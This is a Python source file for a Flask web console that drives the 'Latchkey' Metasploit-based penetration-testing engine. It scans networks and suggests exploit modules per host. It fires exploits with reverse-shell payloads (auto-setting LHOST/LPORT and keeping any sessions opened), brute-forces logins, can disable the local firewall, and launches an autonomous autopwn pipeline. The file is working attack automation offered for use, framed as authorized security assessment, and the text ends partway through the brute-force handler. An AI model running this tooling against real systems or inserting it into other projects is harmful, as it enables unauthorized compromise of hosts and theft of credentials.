#!/usr/bin/env python3
# =============================================================================
# Location    automation/webgui.py
# Author      Keith Pachulski
# Company     Red Cell Security LLC
# Email       keith@redcellsecurity.org
# Website     www.redcellsecurity.org
#
# License     MIT License
#
# Purpose     Browser-based control console for the Latchkey engine, an
#             Armitage-style front end that drives the SAME scanner, Metasploit
#             RPC client, and run state the orchestrator uses. Scan a scope,
#             browse and search Metasploit modules, fire a module/payload at a
#             host by hand, brute credentials, run unauthenticated-access
#             checks, drive interactive sessions, and launch the autonomous
#             autopwn pipeline, all from a laptop or tablet over HTTP.
#
#             This is a pure add-on: it imports and reuses state.py, scanner.py,
#             msf.py, system.py, and orchestrator.py unchanged. Live updates are
#             pushed to the browser with Server-Sent Events (no websocket
#             dependency); commands are ordinary POSTs. The server binds
#             127.0.0.1 by default (reach it with an SSH port-forward); bind a
#             routable address with --host and it is gated by a bearer token.
#
# SECURITY NOTICE
#             This software is intended for authorized security assessment and
#             defensive operations only. Use it exclusively on systems you own or
#             are explicitly permitted to test. Unauthorized use may violate law.
#
# DISCLAIMER
#             This software is provided "as is" without warranty of any kind. The
#             author and Red Cell Security LLC accept no liability for damage or
#             misuse arising from its operation.
# =============================================================================
"""
webgui.py - Flask control console for the Latchkey engine.

The console is a thin, stateful adapter. It holds one AppState: the connected
MsfClient and Scanner, a shared FirewallManager and the msfrpcd lifecycle, the
current RunState (the single model the UI renders), a small job registry for
long-running actions, and the set of Server-Sent-Events subscribers. Every
mutation the UI makes goes through the same engine APIs the orchestrator uses,
so the manual path and the autopwn path produce identical findings in one
RunState.

Threading: Flask runs threaded, so each request is its own thread. Long actions
(scan, fire, brute, aux, autopwn) run on background threads and report progress
through the activity feed; the browser re-reads state on each feed tick. msfrpcd
RPC calls are independent HTTP posts and safe to overlap, exactly as they do in
the orchestrator; per-session console reads/writes are serialized with a
per-session lock so two reads never interleave.
"""

from __future__ import annotations

# =============================================================================
# Runtime venv bootstrap. Mirrors orchestrator.py so `sudo python3 webgui.py`
# just works: the engine runtime (rich, pymetasploit3) plus flask live in the
# same root-owned venv, and we re-exec under it on first run. The orchestrator's
# own bootstrap sentinel is set here before it is ever imported, so importing
# orchestrator later never re-triggers a bootstrap or a re-exec.
# =============================================================================
import os
import subprocess
import sys

DEFAULT_VENV_DIR = "/opt/va-pt-venv"
RUNTIME_DEPS = ("rich", "pymetasploit3", "flask")
_REEXEC_SENTINEL = "VAPT_RUNTIME_BOOTSTRAPPED"


def _boot_fatal(msg):
    print(f"error: {msg}", file=sys.stderr)
    raise SystemExit(1)


def _boot_arg_value(argv, name, default):
    prefix = name + "="
    for i, a in enumerate(argv):
        if a == name and i + 1 < len(argv):
            return argv[i + 1]
        if a.startswith(prefix):
            return a[len(prefix):]
    return default


def _venv_python(venv_dir):
    return os.path.join(venv_dir, "bin", "python")


def _venv_ready(venv_python, deps):
    if not os.access(venv_python, os.X_OK):
        return False
    try:
        proc = subprocess.run([venv_python, "-c", "import " + ", ".join(deps)],
                              stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
                              stderr=subprocess.DEVNULL)
    except OSError:
        return False
    return proc.returncode == 0


def _build_venv(venv_dir, venv_python, deps):
    if not os.path.exists(venv_python):
        print(f"runtime: creating venv at {venv_dir} (one time)", file=sys.stderr)
        try:
            proc = subprocess.run([sys.executable, "-m", "venv", venv_dir],
                                  stdin=subprocess.DEVNULL, stdout=subprocess.PIPE,
                                  stderr=subprocess.PIPE)
        except OSError as e:
            _boot_fatal(f"could not create venv at {venv_dir}: {e}")
        if proc.returncode != 0:
            detail = (proc.stderr or proc.stdout).decode(errors="replace").strip()
            _boot_fatal(f"could not create venv at {venv_dir}: {detail}")
    print(f"runtime: installing {', '.join(deps)} into {venv_dir}", file=sys.stderr)
    try:
        proc = subprocess.run([venv_python, "-m", "pip", "install", *deps],
                              stdin=subprocess.DEVNULL)
    except OSError as e:
        _boot_fatal(f"pip not runnable: {e}")
    if proc.returncode != 0:
        _boot_fatal(f"pip install of {', '.join(deps)} into {venv_dir} failed")


def _bootstrap_runtime():
    argv = sys.argv[1:]
    if "-h" in argv or "--help" in argv or "--no-venv" in argv:
        os.environ.setdefault(_REEXEC_SENTINEL, "1")
        return
    if os.environ.get(_REEXEC_SENTINEL):
        return
    venv_dir = _boot_arg_value(argv, "--venv-dir", DEFAULT_VENV_DIR)
    if os.path.realpath(sys.prefix) == os.path.realpath(venv_dir):
        os.environ[_REEXEC_SENTINEL] = "1"
        return
    venv_python = _venv_python(venv_dir)
    if not _venv_ready(venv_python, RUNTIME_DEPS):
        if not (hasattr(os, "geteuid") and os.geteuid() == 0):
            _boot_fatal(
                f"runtime venv at {venv_dir} is not built with {', '.join(RUNTIME_DEPS)}; "
                "re-run with sudo to create it (one time), or pass --no-venv if those "
                "are already importable by this interpreter")
        _build_venv(venv_dir, venv_python, RUNTIME_DEPS)
    os.environ[_REEXEC_SENTINEL] = "1"
    print(f"runtime: handing off to {venv_python}", file=sys.stderr)
    try:
        os.execv(venv_python, [venv_python, os.path.abspath(sys.argv[0])] + sys.argv[1:])
    except OSError as e:
        _boot_fatal(f"could not re-exec under venv python: {e}")


_bootstrap_runtime()

# ---------------------------------------------------------------------------
import argparse
import json
import logging
import queue
import secrets
import threading
import time
from functools import wraps

from flask import (Flask, Response, abort, jsonify, make_response, request,
                   send_from_directory)

from state import (RunState, HostState, Host, Candidate, Service,
                   TERMINAL_STATES, TOOL, VERSION)
from scanner import Scanner, ScanConfig, NmapError
from msf import (MsfClient, MsfConfig, MsfUnavailable, RANK_VALUES,
                 login_module_for, _strip_type, _select_payloads, _lhost_for,
                 BRUTE_USER_SEED, BRUTE_PASS_SEED, locate_wordlist,
                 write_builtin_wordlists)
from system import (FirewallManager, MsfdManager, find_msfrpcd, resolve_run_as,
                    PreflightError)

logger = logging.getLogger("latchkey.web")

WEB_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "web")
CONFIG_FILE = ".orchestration_config"


# ===========================================================================
# Serialization: engine dataclasses -> JSON-safe dicts the SPA consumes.
# ===========================================================================

def _cve_dict(c):
    return {"id": c.cve_id, "cvss": c.cvss, "exploit": c.exploit, "source": c.source}


def _service_dict(s):
    return {
        "port": s.port, "protocol": s.protocol, "name": s.name,
        "product": s.product, "version": s.version, "cpe": s.cpe,
        "method": s.method, "conf": s.conf,
        "cves": [_cve_dict(c) for c in s.cves],
        "cve_count": len(s.cves),
        "exploit_cves": sum(1 for c in s.cves if c.exploit),
    }


def _candidate_dict(c):
    return {
        "module": c.module, "cve_id": c.cve_id, "rank": c.rank, "port": c.port,
        "source": c.source, "fire_status": c.fire_status,
        "fire_detail": c.fire_detail,
    }


def _session_dict(s):
    return {
        "session_id": s.session_id, "module": s.module, "payload": s.payload,
        "info": s.info, "port": s.port, "opened_at": s.opened_at,
        "proof": s.proof, "released_at": s.released_at,
    }


def _credential_dict(c):
    return {
        "service": c.service, "port": c.port, "username": c.username,
        "password": c.password, "module": c.module, "session_id": c.session_id,
    }


def _access_dict(a):
    return {"service": a.service, "port": a.port, "module": a.module,
            "proof": a.proof}


def host_dict(h):
    return {
        "ip": h.ip, "hostname": h.hostname, "state": h.state.value,
        "os_match": h.os_match, "arch": h.arch,
        "open_ports": len(h.services),
        "services": [_service_dict(s) for s in h.services],
        "candidates": [_candidate_dict(c) for c in h.candidates],
        "sessions": [_session_dict(s) for s in h.sessions],
        "credentials": [_credential_dict(c) for c in h.credentials],
        "access": [_access_dict(a) for a in h.access],
        "session_count": len(h.sessions),
        "credential_count": len(h.credentials),
        "access_count": len(h.access),
        "cve_count": h.cve_count,
        "exploit_cve_count": h.exploit_cve_count,
        "error": h.error, "notes": h.notes,
        "last_op": h.last_op,
        "unreachable_cause": h.unreachable_cause,
        "updated_at": h.updated_at,
    }


def stats_dict(s):
    return {
        "total": s.total, "queued": s.queued, "live": s.live, "down": s.down,
        "unreachable": s.unreachable, "scanning": s.scanning,
        "analyzed": s.analyzed, "attacking": s.attacking,
        "compromised": s.compromised, "clean": s.clean, "errored": s.errored,
        "completed": s.completed, "sessions": s.sessions,
        "credentials": s.credentials, "access": s.access, "cves": s.cves,
        "exploit_cves": s.exploit_cves, "active_workers": s.active_workers,
        "phase": s.phase, "mode": s.mode, "elapsed": s.elapsed,
    }


# ===========================================================================
# Application state.
# ===========================================================================

class Job:
    """One long-running action (scan, fire, brute, aux, autopwn). Rendered in the
    Jobs panel and the activity feed; carries a terminal result the UI reads."""
    _seq = 0
    _seq_lock = threading.Lock()

    def __init__(self, kind, label):
        with Job._seq_lock:
            Job._seq += 1
            self.id = Job._seq
        self.kind = kind
        self.label = label
        self.state = "running"          # running | done | error
        self.detail = ""
        self.started = time.time()
        self.finished = 0.0

    def dict(self):
        return {"id": self.id, "kind": self.kind, "label": self.label,
                "state": self.state, "detail": self.detail,
                "started": self.started, "finished": self.finished}


class AppState:
    def __init__(self, mcfg, scfg, args):
        self.mcfg = mcfg
        self.scfg = scfg
        self.args = args
        self.lock = threading.RLock()
        self.run = RunState(mode="manual", checkpoint_path=None,
                            findings_path=None)
        self.run.set_phase("idle")
        self.msf: MsfClient | None = None
        self.scanner: Scanner | None = None
        self.fw = FirewallManager()
        self.msfd: MsfdManager | None = None
        self.connected = False
        self.engine_error = ""
        self.jobs: dict[int, Job] = {}
        self._subscribers: list[queue.Queue] = []
        self._sub_lock = threading.Lock()
        self._session_locks: dict[str, threading.Lock] = {}
        self._sl_lock = threading.Lock()
        # autopwn
        self.autopwn_orch = None
        self.autopwn_thread = None
        self._wordlists = None

    # -- activity / SSE --

    def publish(self, source, text):
        ev = {"ts": time.time(), "source": source, "text": text}
        with self._sub_lock:
            subs = list(self._subscribers)
        for q in subs:
            try:
                q.put_nowait(("activity", ev))
            except queue.Full:
                pass

    def on_activity(self, source, text):
        """Callback handed to Scanner and MsfClient. Mirrors the TUI feed into
        both the shared RunState (so autopwn and manual share one history) and
        the SSE stream."""
        try:
            self.run.record_activity(source, text)
        except Exception:
            pass
        self.publish(source, text)

    def subscribe(self):
        q = queue.Queue(maxsize=1000)
        with self._sub_lock:
            self._subscribers.append(q)
        return q

    def unsubscribe(self, q):
        with self._sub_lock:
            if q in self._subscribers:
                self._subscribers.remove(q)

    def tick(self):
        """Nudge every SSE client to re-read state."""
        with self._sub_lock:
            subs = list(self._subscribers)
        for q in subs:
            try:
                q.put_nowait(("tick", {"ts": time.time()}))
            except queue.Full:
                pass

    # -- jobs --

    def new_job(self, kind, label):
        j = Job(kind, label)
        with self.lock:
            self.jobs[j.id] = j
        self.publish(kind, f"{label}")
        self.tick()
        return j

    def finish_job(self, job, state, detail=""):
        job.state = state
        job.detail = detail
        job.finished = time.time()
        self.publish(job.kind, f"{job.label}: {detail or state}")
        self.tick()

    def jobs_list(self):
        with self.lock:
            return [j.dict() for j in sorted(self.jobs.values(),
                                             key=lambda j: j.id, reverse=True)][:60]

    # -- per-session locks --

    def session_lock(self, sid):
        with self._sl_lock:
            lk = self._session_locks.get(str(sid))
            if lk is None:
                lk = threading.Lock()
                self._session_locks[str(sid)] = lk
            return lk

    # -- engine lifecycle --

    def connect_engine(self):
        """Ensure msfrpcd is up (autostart unless disabled) and connect the shared
        MsfClient. Idempotent. Returns (ok, message)."""
        with self.lock:
            if self.connected and self.msf is not None:
                return True, "already connected"
            a = self.args
            cfgfile_pw = _read_config_password()
            if not self.mcfg.password:
                self.mcfg.password = cfgfile_pw or (
                    _ensure_config_password() if not a.no_msf_autostart
                    else "")
            msfrpcd_path = a.msfrpcd_path
            run_as = None
            if not a.no_msf_autostart:
                found = (msfrpcd_path if msfrpcd_path != "msfrpcd"
                         else find_msfrpcd())
                if not found:
                    msg = ("msfrpcd not found; pass --msfrpcd-path or start it "
                           "yourself and use --no-msf-autostart")
                    self.engine_error = msg
                    return False, msg
                msfrpcd_path = found
                try:
                    run_as = resolve_run_as(a.msf_user)
                except PreflightError as e:
                    self.engine_error = str(e)
                    return False, str(e)
            self.msfd = MsfdManager(
                host=self.mcfg.host, port=self.mcfg.port,
                password=self.mcfg.password, ssl=self.mcfg.ssl,
                username=self.mcfg.username, msfrpcd_path=msfrpcd_path,
                autostart=not a.no_msf_autostart, run_as=run_as)
            try:
                self.msfd.ensure()
            except PreflightError as e:
                self.engine_error = f"msfrpcd: {e}"
                return False, self.engine_error
            self.msf = MsfClient(self.mcfg, on_activity=self.on_activity)
            try:
                self.msf.connect()
            except MsfUnavailable as e:
                self.engine_error = f"msfrpcd connect failed: {e}"
                self.msf = None
                return False, self.engine_error
            self.scanner = Scanner(self.scfg, on_activity=self.on_activity)
            self.connected = True
            self.engine_error = ""
            self.on_activity("phase", f"engine connected to msfrpcd "
                                      f"{self.mcfg.host}:{self.mcfg.port}")
            return True, "connected"

    def status_dict(self):
        fw = self.fw.status()
        msfd = self.msfd.status() if self.msfd else {}
        sessions = 0
        if self.msf is not None:
            try:
                sessions = len(self.msf.session_list())
            except Exception:
                sessions = 0
        autopwn = (self.autopwn_thread is not None
                   and self.autopwn_thread.is_alive())
        return {
            "tool": TOOL, "version": VERSION,
            "connected": self.connected,
            "engine_error": self.engine_error,
            "msf": {"host": self.mcfg.host, "port": self.mcfg.port,
                    "live_sessions": sessions},
            "firewall": fw,
            "msfd": msfd,
            "autopwn_running": autopwn,
            "stats": stats_dict(self.run.stats()),
        }

    def resolve_wordlists(self):
        if self._wordlists is not None:
            return self._wordlists
        u = locate_wordlist(BRUTE_USER_SEED)
        p = locate_wordlist(BRUTE_PASS_SEED)
        if u and p:
            self._wordlists = (u, p)
        else:
            self._wordlists = write_builtin_wordlists()
        return self._wordlists


APP = None   # set in main()


# ===========================================================================
# Config-file password helpers (shared 0600 .orchestration_config).
# ===========================================================================

def _read_config_password():
    try:
        with open(CONFIG_FILE) as f:
            pw = json.load(f).get("msf_rpc_password", "")
        return pw if isinstance(pw, str) else ""
    except (OSError, ValueError):
        return ""


def _ensure_config_password():
    pw = _read_config_password()
    if pw:
        return pw
    pw = secrets.token_urlsafe(32)
    data = {}
    try:
        with open(CONFIG_FILE) as f:
            data = json.load(f)
    except (OSError, ValueError):
        data = {}
    data["msf_rpc_password"] = pw
    data.setdefault("version", 1)
    try:
        import tempfile
        d = os.path.dirname(os.path.abspath(CONFIG_FILE)) or "."
        fd, tmp = tempfile.mkstemp(prefix=".orch_", dir=d)
        os.fchmod(fd, 0o600)
        with os.fdopen(fd, "w") as f:
            f.write(json.dumps(data, indent=2) + "\n")
        os.replace(tmp, CONFIG_FILE)
    except OSError as e:
        logger.warning("could not persist msfrpcd password: %s", e)
    return pw


# ===========================================================================
# Flask app + token auth.
# ===========================================================================

app = Flask(__name__, static_folder=None)
_TOKEN = ""


def _check_token():
    if not _TOKEN:
        return True
    tok = (request.headers.get("X-Latchkey-Token")
           or request.cookies.get("lk_token")
           or request.args.get("token"))
    return tok == _TOKEN


def require_token(fn):
    @wraps(fn)
    def wrap(*a, **k):
        if not _check_token():
            abort(401)
        return fn(*a, **k)
    return wrap


@app.after_request
def _nocache(resp):
    resp.headers["Cache-Control"] = "no-store"
    return resp


@app.route("/")
def index():
    if not _check_token():
        # allow ?token= to set the cookie then redirect to a clean URL
        tok = request.args.get("token")
        if tok and tok == _TOKEN:
            resp = make_response(send_from_directory(WEB_DIR, "index.html"))
            resp.set_cookie("lk_token", tok, httponly=True, samesite="Lax")
            return resp
        return Response("401 - token required. Open the URL printed at startup "
                        "(it carries ?token=...).", status=401,
                        mimetype="text/plain")
    return send_from_directory(WEB_DIR, "index.html")


@app.route("/static/<path:fn>")
def static_files(fn):
    return send_from_directory(WEB_DIR, fn)


# -- read endpoints ---------------------------------------------------------

@app.route("/api/status")
@require_token
def api_status():
    return jsonify(APP.status_dict())


@app.route("/api/hosts")
@require_token
def api_hosts():
    hosts = [host_dict(h) for h in APP.run.snapshot_hosts()]
    hosts.sort(key=lambda h: _ip_sort_key(h["ip"]))
    return jsonify({"hosts": hosts, "stats": stats_dict(APP.run.stats())})


@app.route("/api/jobs")
@require_token
def api_jobs():
    return jsonify({"jobs": APP.jobs_list()})


@app.route("/api/activity")
@require_token
def api_activity():
    items = [{"ts": a.ts, "source": a.source, "text": a.text}
             for a in APP.run.recent_activity(200)]
    return jsonify({"activity": items})


@app.route("/api/stream")
@require_token
def api_stream():
    q = APP.subscribe()

    def gen():
        # prime with a tick so the client refreshes immediately
        yield _sse("tick", {"ts": time.time()})
        try:
            while True:
                try:
                    kind, data = q.get(timeout=15)
                    yield _sse(kind, data)
                except queue.Empty:
                    yield _sse("ping", {"ts": time.time()})
        except GeneratorExit:
            pass
        finally:
            APP.unsubscribe(q)

    return Response(gen(), mimetype="text/event-stream",
                    headers={"Cache-Control": "no-cache",
                             "X-Accel-Buffering": "no"})


def _sse(event, data):
    return f"event: {event}\ndata: {json.dumps(data)}\n\n"


# -- engine lifecycle -------------------------------------------------------

@app.route("/api/engine/connect", methods=["POST"])
@require_token
def api_engine_connect():
    ok, msg = APP.connect_engine()
    APP.tick()
    return jsonify({"ok": ok, "message": msg, "status": APP.status_dict()})


@app.route("/api/firewall/<action>", methods=["POST"])
@require_token
def api_firewall(action):
    if action == "disable":
        try:
            backend = APP.fw.disable()
            APP.on_activity("phase", f"firewall disabled ({backend.value})")
        except Exception as e:
            return jsonify({"ok": False, "message": str(e)}), 500
    elif action == "restore":
        try:
            APP.fw.restore()
            APP.on_activity("phase", "firewall restored")
        except Exception as e:
            return jsonify({"ok": False, "message": str(e)}), 500
    else:
        abort(404)
    APP.tick()
    return jsonify({"ok": True, "firewall": APP.fw.status()})


# -- module search / info ---------------------------------------------------

@app.route("/api/modules/search")
@require_token
def api_modules_search():
    if not _engine_ready():
        return jsonify({"error": "engine not connected"}), 409
    term = (request.args.get("q") or "").strip()
    if not term:
        return jsonify({"results": []})
    try:
        res = APP.msf._client.modules.search(term) or []
    except Exception as e:
        return jsonify({"error": f"search failed: {e}"}), 500
    out = []
    for e in res:
        out.append({
            "type": e.get("type", ""),
            "fullname": e.get("fullname", ""),
            "name": e.get("name", ""),
            "rank": e.get("rank", ""),
            "disclosure": e.get("disclosure_date", "")
                          or e.get("disclosuredate", ""),
            "cve": _entry_cves(e),
        })
    # exploits first, then auxiliary, then everything else; rank desc within
    order = {"exploit": 0, "auxiliary": 1, "post": 2, "payload": 3}
    out.sort(key=lambda m: (order.get(m["type"], 9), -_rank_num(m["rank"]),
                            m["fullname"]))
    return jsonify({"results": out[:400], "count": len(out)})


@app.route("/api/module/info")
@require_token
def api_module_info():
    if not _engine_ready():
        return jsonify({"error": "engine not connected"}), 409
    full = (request.args.get("fullname") or "").strip()
    if not full:
        return jsonify({"error": "fullname required"}), 400
    mtype = full.split("/", 1)[0]
    if mtype not in ("exploit", "auxiliary", "post", "payload"):
        mtype = "exploit"
    ref = _strip_type(full)
    cl = APP.msf._client
    info = {}
    opts_meta = {}
    try:
        info = cl.call("module.info", [mtype, ref]) or {}
    except Exception as e:
        logger.debug("module.info failed %s: %s", full, e)
    try:
        opts_meta = cl.call("module.options", [mtype, ref]) or {}
    except Exception as e:
        logger.debug("module.options failed %s: %s", full, e)
    options = []
    if isinstance(opts_meta, dict):
        for name, meta in opts_meta.items():
            if not isinstance(meta, dict):
                continue
            options.append({
                "name": name,
                "required": bool(meta.get("required")),
                "advanced": bool(meta.get("advanced")),
                "default": meta.get("default"),
                "desc": meta.get("desc", ""),
                "type": meta.get("type", ""),
                "enums": meta.get("enums", []),
            })
    options.sort(key=lambda o: (not o["required"], o["advanced"], o["name"]))
    payloads = []
    targets = {}
    if mtype == "exploit":
        try:
            ex = cl.modules.use("exploit", ref)
            payloads = sorted(ex.payloads or [])
        except Exception as e:
            logger.debug("payload list failed %s: %s", full, e)
        raw_t = info.get("targets") if isinstance(info, dict) else None
        if isinstance(raw_t, dict):
            targets = {str(k): v for k, v in raw_t.items()}
    return jsonify({
        "fullname": full, "type": mtype,
        "name": info.get("name", "") if isinstance(info, dict) else "",
        "rank": info.get("rank", "") if isinstance(info, dict) else "",
        "description": (info.get("description", "")
                        if isinstance(info, dict) else "").strip(),
        "references": _info_refs(info),
        "options": options,
        "payloads": payloads,
        "targets": targets,
    })


# -- scan -------------------------------------------------------------------

@app.route("/api/scan", methods=["POST"])
@require_token
def api_scan():
    if not _engine_ready():
        return jsonify({"error": "engine not connected"}), 409
    body = request.get_json(force=True, silent=True) or {}
    scope = (body.get("scope") or "").strip()
    if not scope:
        return jsonify({"error": "scope required"}), 400
    full_ports = bool(body.get("full_ports", False))
    try:
        targets = _expand_scope(scope)
    except Exception as e:
        return jsonify({"error": f"bad scope: {e}"}), 400
    if not targets:
        return jsonify({"error": "scope expanded to no targets"}), 400
    if len(targets) > 4096:
        return jsonify({"error": f"scope is {len(targets)} hosts; refine to "
                                 "<=4096 for the manual console"}), 400
    job = APP.new_job("scan", f"scan {scope} ({len(targets)} host(s))")
    t = threading.Thread(target=_scan_worker,
                         args=(job, targets, full_ports), daemon=True)
    t.start()
    return jsonify({"ok": True, "job": job.dict(), "targets": len(targets)})


def _scan_worker(job, targets, full_ports):
    run = APP.run
    scanner = APP.scanner
    msf = APP.msf
    # preserve the scanner's configured full/selected-port behavior per request
    scanner.cfg.full_ports = full_ports
    try:
        for ip in targets:
            if not run.has_host(ip):
                run.add_host(ip)
        run.set_phase("discovery")
        APP.tick()
        results = scanner.discover(targets)
        live = []
        for ip in targets:
            dr = results.get(ip)
            st = run.get_state(ip)
            if dr is not None and dr.up:
                if dr.hostname:
                    run.set_hostname(ip, dr.hostname)
                run.set_services(ip, dr.services)
                if st == HostState.QUEUED:
                    run.transition(ip, HostState.DISCOVERED)
                live.append(ip)
            else:
                if st == HostState.QUEUED:
                    run.transition(ip, HostState.DOWN)
        APP.tick()
        run.set_phase("scan")
        for ip in live:
            st = run.get_state(ip)
            if st != HostState.DISCOVERED:
                continue
            run.transition(ip, HostState.SCANNING)
            run.set_host_op(ip, f"version/vulners scan of {ip}")
            try:
                ports = None if full_ports else [s.port for s in
                                                 run.host_copy(ip).services]
                hostname, os_family, services = scanner.vulners_scan(ip, ports)
            except NmapError as e:
                run.set_error(ip, f"scan failed: {e}")
                continue
            if hostname:
                run.set_hostname(ip, hostname)
            if os_family:
                run.set_fingerprint(ip, os_match=os_family)
            if services:
                run.set_services(ip, services)
            run.transition(ip, HostState.ANALYZED)
            # suggest attacks: assemble candidates like the orchestrator does
            _populate_candidates(ip)
            APP.tick()
        APP.finish_job(job, "done", f"{len(live)} live of {len(targets)}")
    except Exception as e:
        logger.exception("scan worker failed")
        APP.finish_job(job, "error", str(e))
    finally:
        run.set_phase("idle")
        APP.tick()


def _populate_candidates(ip):
    """Build the suggested-attack list for a host exactly as the analyze phase
    does, so the host detail panel shows the same candidates autopwn would fire."""
    host = APP.run.host_copy(ip)
    if host is None:
        return
    cands = []
    for svc in host.services:
        try:
            cands.extend(APP.msf.candidates_for_service(svc, host.os_match))
            cands.extend(APP.msf.unauth_candidates_for_service(svc))
        except Exception as e:
            logger.debug("candidate build failed %s:%s: %s", ip, svc.port, e)
    if cands:
        APP.run.set_candidates(ip, cands)


@app.route("/api/host/<ip>/analyze", methods=["POST"])
@require_token
def api_host_analyze(ip):
    if not _engine_ready():
        return jsonify({"error": "engine not connected"}), 409
    if not APP.run.has_host(ip):
        return jsonify({"error": "unknown host"}), 404
    job = APP.new_job("analyze", f"find attacks {ip}")
    t = threading.Thread(target=_analyze_worker, args=(job, ip), daemon=True)
    t.start()
    return jsonify({"ok": True, "job": job.dict()})


def _analyze_worker(job, ip):
    try:
        _populate_candidates(ip)
        n = len(APP.run.host_copy(ip).candidates)
        APP.finish_job(job, "done", f"{n} candidate(s)")
    except Exception as e:
        APP.finish_job(job, "error", str(e))


# -- fire -------------------------------------------------------------------

@app.route("/api/fire", methods=["POST"])
@require_token
def api_fire():
    if not _engine_ready():
        return jsonify({"error": "engine not connected"}), 409
    body = request.get_json(force=True, silent=True) or {}
    ip = (body.get("ip") or "").strip()
    module = (body.get("module") or "").strip()
    port = int(body.get("port") or 0)
    payload = (body.get("payload") or "").strip()
    options = body.get("options") or {}
    rank = (body.get("rank") or "").strip()
    if not ip or not module:
        return jsonify({"error": "ip and module required"}), 400
    if not APP.run.has_host(ip):
        APP.run.add_host(ip)
    job = APP.new_job("fire", f"fire {module} @ {ip}:{port or '?'}")
    t = threading.Thread(target=_fire_worker,
                         args=(job, ip, module, port, payload, options, rank),
                         daemon=True)
    t.start()
    return jsonify({"ok": True, "job": job.dict()})


def _fire_worker(job, ip, module, port, payload, options, rank):
    run = APP.run
    msf = APP.msf
    try:
        host = run.host_copy(ip)
        if host is None:
            run.add_host(ip)
            host = run.host_copy(ip)
        # make sure the module shows up as a candidate on the host
        if not any(c.module == module and c.port == port
                   for c in host.candidates):
            src = "auxiliary" if module.startswith("auxiliary/") else "msf"
            run.add_candidate(ip, Candidate(module=module, port=port, rank=rank,
                                            source=src))
            host = run.host_copy(ip)
        # move the host into the attacking state if it is somewhere sensible
        _maybe_attacking(ip)
        if module.startswith("auxiliary/"):
            session, status, detail = _run_aux_module(ip, module, port)
        elif payload or options:
            session, status, detail = _manual_fire(host, ip, module, port,
                                                    payload, options)
        else:
            cand = Candidate(module=module, port=port, rank=rank, source="msf")
            session, status, detail = msf.fire(cand, host, ip, port)
            if session is not None:
                run.add_session(ip, session)
        run.update_candidate_fire(ip, module, status, detail)
        if status == "session" or (session is not None):
            _finalize_host(ip)
        APP.finish_job(job, "done" if status in ("session", "access") else
                       ("error" if status in ("error",) else "done"),
                       f"{status}: {detail}")
    except Exception as e:
        logger.exception("fire worker failed")
        APP.finish_job(job, "error", str(e))
    finally:
        APP.tick()


def _run_aux_module(ip, module, port):
    """Run an auxiliary/unauth module and record any proven access."""
    host = APP.run.host_copy(ip)
    svc_name = next((s.name for s in host.services if s.port == port), "")
    cand = Candidate(module=module, port=port, source="unauth"
                     if not module.startswith("auxiliary/") else "auxiliary")
    access, detail = APP.msf.run_auxiliary(cand, ip, port, svc_name)
    for acc in access:
        APP.run.add_access(ip, acc)
    status = "access" if access else "no_access"
    return None, status, detail


def _manual_fire(host, ip, module, port, payload_name, options):
    """Fire an exploit with a hand-picked payload and/or custom options. Mirrors
    the engine's _fire_once option/LHOST/LPORT handling and reuses the client's
    LPORT pool and session matcher, but keeps any session it opens (it is a real
    attack, not a retest). Returns (Session|None, status, detail)."""
    msf = APP.msf
    cl = msf._client
    lport = msf._lport_acquire()
    if lport is None:
        return None, "blocked", "LPORT pool exhausted"
    job_id = None
    try:
        exploit = cl.modules.use("exploit", _strip_type(module))
        # pick payload: explicit choice, else the engine's best reverse pick
        if payload_name:
            payloads = [payload_name]
        else:
            payloads = _select_payloads(exploit, module, host)
        if not payloads:
            return None, "blocked", "no compatible payload"
        payload = cl.modules.use("payload", payloads[0])
        lhost = msf.cfg.lhost or _lhost_for(ip)
        if not lhost:
            return None, "blocked", "could not derive LHOST"
        # core targeting
        _set_opt(exploit, "RHOSTS", ip)
        _set_opt(exploit, "RHOST", ip)
        if port:
            _set_opt(exploit, "RPORT", int(port))
        _set_opt(payload, "LHOST", lhost)
        _set_opt(payload, "LPORT", int(lport))
        if "SRVHOST" in exploit.options:
            _set_opt(exploit, "SRVHOST", lhost)
        # operator-supplied options (TARGETURI, USERNAME, TARGET, ...)
        bad = []
        for k, v in (options or {}).items():
            if k in ("RHOSTS", "RHOST", "RPORT", "LHOST", "LPORT"):
                continue
            if k == "TARGET":
                try:
                    exploit.target = int(v)
                    continue
                except Exception:
                    pass
            if not _set_opt(exploit, k, v) and not _set_opt(payload, k, v):
                bad.append(k)
        if bad:
            logger.info("manual fire %s: ignored options not on module: %s",
                        module, ", ".join(bad))
        supplied = set(payload.runoptions)
        outstanding = [o for o in exploit.missing_required if o not in supplied]
        if outstanding:
            return None, "blocked", "unset required: " + ", ".join(sorted(outstanding))
        APP.on_activity("fire", f"execute {module} payload={payloads[0]} "
                                f"LHOST={lhost} LPORT={lport} @ {ip}")
        try:
            before = set(cl.sessions.list.keys())
        except Exception:
            before = set()
        result = exploit.execute(payload=payload)
        if not isinstance(result, dict) or not result.get("uuid"):
            err = ""
            if isinstance(result, dict):
                err = result.get("error_message") or result.get("error_string") or ""
            return None, "blocked", err or "execute returned no uuid"
        job_id = result.get("job_id")
        matched = msf._await_session(result.get("uuid"), msf.cfg.exploit_timeout,
                                     rhost=ip, lport=lport, before=before,
                                     module=module)
        if matched is None:
            return None, "no_session", "fired, no session within timeout"
        sid, sdict = matched
        session = _mk_session(sid, module, payloads[0], port,
                              str(sdict.get("info") or sdict.get("desc") or ""))
        APP.run.add_session(ip, session)
        return session, "session", f"session {sid} ({payloads[0]})"
    except Exception as e:
        logger.warning("manual fire error %s on %s: %s", module, ip, e)
        return None, "error", f"fire error: {e}"
    finally:
        if job_id is not None:
            try:
                cl.jobs.stop(str(job_id))
            except Exception:
                pass
        msf._lport_release(lport)


def _mk_session(sid, module, payload, port, info):
    from state import Session
    return Session(session_id=str(sid), module=module, payload=payload,
                   port=port, info=info)


def _set_opt(mod, key, val):
    """Set one module option if declared. Returns True if it took."""
    try:
        if key not in set(mod.options):
            return False
        mod[key] = val
        return True
    except Exception as e:
        logger.debug("option %s=%r rejected: %s", key, val, e)
        return False


# -- brute ------------------------------------------------------------------

@app.route("/api/brute", methods=["POST"])
@require_token
def api_brute():
    if not _engine_ready():
        return jsonify({"error": "engine not connected"}), 409
    body = request.get_json(force=True, silent=True) or {}
    ip = (body.get("ip") or "").strip()
    port = int(body.get("port") or 0)
    service = (body.get("service") or "").strip()
    module = (body.get("module") or "").strip() or login_module_for(service, port)
    if not ip or not module:
        return jsonify({"error": "ip and a login module required (none maps to "
                                 "this service)"}), 400
